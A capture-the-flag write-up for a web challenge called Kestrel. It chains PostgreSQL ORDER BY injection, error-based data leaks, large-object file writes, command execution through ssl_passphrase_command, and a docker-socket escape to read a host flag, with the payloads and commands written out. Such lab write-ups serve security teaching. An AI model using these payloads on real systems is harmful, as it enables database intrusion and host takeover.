# Kestrel Writeup

*web: boss*

## 1. First Look

kestrel rescue — a wildlife intake log with a form that sorts a table. the form does a plain GET to `/report?order=id&sort=asc`. order is one of `id, species, status, note, logged_on` and sort is `asc` or `desc`.

![kestrel report](screenshots/01-report.png)

the app doesn't hide the database. give it a bad sort and it prints the postgres error verbatim:

```
GET /report?order=id&sort=foo
ERROR:  syntax error at or near "foo"
LINE 1: SELECT * FROM animals ORDER BY id foo
```

![syntax error](screenshots/02-syntax-error.png)

so the query is literally `SELECT * FROM animals ORDER BY {order} {sort}`. order is whitelisted (bad value falls back to id) but sort is pasted straight in. the only guard is `;` in sort -> 400 invalid sort, so no stacked queries.

## 2. Getting a Leak Channel

ORDER BY takes arbitrary scalar expressions, so the injection lives in sort:

```
sort=asc, (select 1)          -> normal table
sort=asc, (select 1/0)        -> ERROR: division by zero (returned in the body)
```

![division by zero](screenshots/03-division-zero.png)

every postgres error is an oracle, the app returns `e.pgerror` as text/plain.

the easy leak is a bad cast, postgres quotes the offending value back:

```
sort=asc, (select cast(version() as int))
ERROR: invalid input syntax for type integer: "PostgreSQL 16.16 (Debian ...)"
```

![cast leak](screenshots/04-cast-leak.png)

for values that already look numeric (oids, pids, counts) i prefixed with an x so the cast always fails:

```
sort=asc, (select cast('x'||(<expr>)::text as int))
```

used a small helper with requests to grab whatever is between `"x` and the closing quote. with that:

```
current_user / session_user -> app
(select rolsuper from pg_roles where rolname=current_user) -> true (the app role is a postgres superuser!)
version() -> PostgreSQL 16.16
pg_read_file, pg_ls_dir, pg_stat_file all worked
```

## 3. Reading the Database Container

read the init scripts with `pg_read_file`:

```
/docker-entrypoint-initdb.d/01-schema.sql -> the animals table
/docker-entrypoint-initdb.d/00-ssl.sh -> appends ssl = on, ssl_cert_file = server.crt, ssl_key_file = server.key, ssl_passphrase_command = '' to postgresql.conf. comment says ssl is restart-context, the rest are reloadable
/usr/local/bin/kestrel-entrypoint.sh -> adds the postgres OS user to group 109 (dockerhost) so it can talk to /var/run/docker.sock after the config-overwrite stage
```

`/var/lib/postgresql/ssl/` has `server.key`, `server.crt` and an encrypted `server-pass.key`. that encrypted key is the big hint.

no flag on the db box. plan: write a file as postgres -> make postgres run a command -> use the docker socket -> read the flag on the host.

## 4. Writing Files Without Semicolons

`;` is blocked but function calls aren't. large object functions work from a subquery:

```sql
select lo_create(9877001)
select count(*) from (select lo_put(9877001, 0, convert_to($q$file contents$q$, 'UTF8'))) s
select lo_export(9877001, '/tmp/payload.sh')
```

`lo_put` returns void and ORDER BY can't sort by void, so wrap it in `count(*)`. `lo_export` has to be a separate request, because it doesn't see an object created in the same statement snapshot (the app commits after each request). payload text is in dollar quotes and can't contain `;` so shell scripts use newlines.

## 5. RCE via ssl_passphrase_command

wrote `/var/lib/postgresql/data/postgresql.auto.conf`:

```ini
ssl = on
ssl_cert_file = '/var/lib/postgresql/ssl/server.crt'
ssl_key_file = '/var/lib/postgresql/ssl/server-pass.key'
ssl_passphrase_command = 'sh /tmp/x7rce.sh'
ssl_passphrase_command_supports_reload = on
```

then triggered a reload:

```
GET /report?order=id&sort=asc, (select pg_reload_conf())
```

postgres now has to ask for the passphrase of the encrypted key, so it runs `ssl_passphrase_command` as the postgres OS user. checked id:

```
uid=999(postgres) gid=999(postgres) groups=999(postgres),101(ssl-cert),109(dockerhost)
```

`109(dockerhost)` is the group from the entrypoint script, so postgres can use `/var/run/docker.sock`.

since the passphrase command is one shot, the script started a small polling loop (`/tmp/x7loop.sh`) that runs commands dropped into `/tmp/x7cmd.tmp`, so i could run several commands after that. one detour: i first generated my own encrypted key and cert and wrote them to `/tmp`, but the passphrase command never fired. switching to the pre-provisioned `server-pass.key` + `server.crt` worked on the first reload.

## 6. Docker Socket to Host Flag

from the loop, `docker ps` worked. the db container has `/var/run/docker.sock` mounted, so:

```
docker run --rm -v /:/host --entrypoint sh web-kestrel-web -c 'cat /host/opt/kestrel-pristine/flag'
```

output:

```
rectf26{0rd3r_by_t0_c0nf1g_t0_d0ck3r_s0ck_r00t}
```

the flag name is the whole kill chain: order by -> config overwrite -> docker sock -> root.

```
rectf26{0rd3r_by_t0_c0nf1g_t0_d0ck3r_s0ck_r00t}
```
